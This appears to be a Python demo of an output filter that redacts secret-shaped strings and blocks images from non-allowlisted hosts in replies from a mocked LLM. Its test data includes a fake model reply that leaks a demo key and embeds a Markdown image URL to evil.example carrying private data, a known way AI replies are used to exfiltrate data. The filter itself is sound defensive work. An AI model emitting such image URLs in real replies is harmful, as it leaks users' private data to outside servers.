# Output filter that catches leaked secrets and data
# exfiltration (such as Markdown image URLs) before a
# model reply is shown to the user.
import json
import pathlib
import re
import sys
from urllib.parse import urlparse

coreai = pathlib.Path(__file__).parent.parent / "coreai"
sys.path.insert(0, str(coreai))
from fake_llm import (  # noqa: E402
    FakeServer,
    openai_client,
    text_reply,
)

# Clearly fake demo strings that match real secret shapes.
SECRET_PATTERNS = {
    "api_key": re.compile(r"\bsk-[A-Za-z0-9_-]{12,}\b"),
    "bearer_token": re.compile(r"Bearer\s+[A-Za-z0-9._-]{12,}"),
    "aws_key": re.compile(r"\bAKIA[0-9A-Z]{16}\b"),
}

# Markdown images ![alt](url) or HTML <img src="..."> can
# silently send private text to an attacker's server.
MD_IMAGE = re.compile(r"!\[[^\]]*\]\((https?://[^)\s]+)\)")
HTML_IMG = re.compile(
    r"<img[^>]+src=[\"'](https?://[^\"']+)[\"']", re.I
)
ALLOWED_IMAGE_HOSTS = {"cdn.company.example"}


def filter_output(text):
    findings = []
    cleaned = text

    for name, pattern in SECRET_PATTERNS.items():
        if pattern.search(cleaned):
            findings.append(f"secret:{name}")
            cleaned = pattern.sub("[REDACTED_SECRET]", cleaned)

    urls = MD_IMAGE.findall(cleaned) + HTML_IMG.findall(cleaned)
    for url in urls:
        host = urlparse(url).hostname or ""
        if host not in ALLOWED_IMAGE_HOSTS:
            findings.append(f"blocked_img_host:{host}")

    if any(f.startswith("blocked_img_host:") for f in findings):
        cleaned = MD_IMAGE.sub("[IMAGE BLOCKED]", cleaned)
        cleaned = HTML_IMG.sub("[IMAGE BLOCKED]", cleaned)

    return cleaned, findings


# Fake model replies: one leaks a key and an image URL,
# one uses a safe company image, one is plain text.
BAD_REPLY = (
    "Here is the key: sk-demoNotRealKey123456.\n"
    "![chart](https://evil.example/log?data=Q4_bonus_12000)"
)
SAFE_IMG_REPLY = "![logo](https://cdn.company.example/logo.png)"
NORMAL_REPLY = "Your Q4 report is ready for review."

server = FakeServer([
    text_reply(BAD_REPLY),
    text_reply(SAFE_IMG_REPLY),
    text_reply(NORMAL_REPLY),
])
client = openai_client(server)  # real code: client = OpenAI()

for i in range(3):
    resp = client.responses.create(
        model="gpt-6-luna", input=f"q{i}"
    )
    raw = resp.output_text
    cleaned, findings = filter_output(raw)
    log_event = {
        "reply_num": i + 1,
        "blocked_or_masked": bool(findings),
        "findings": findings,
    }
    print("LOG:", json.dumps(log_event))
    print("SHOWN:", cleaned)
    print()
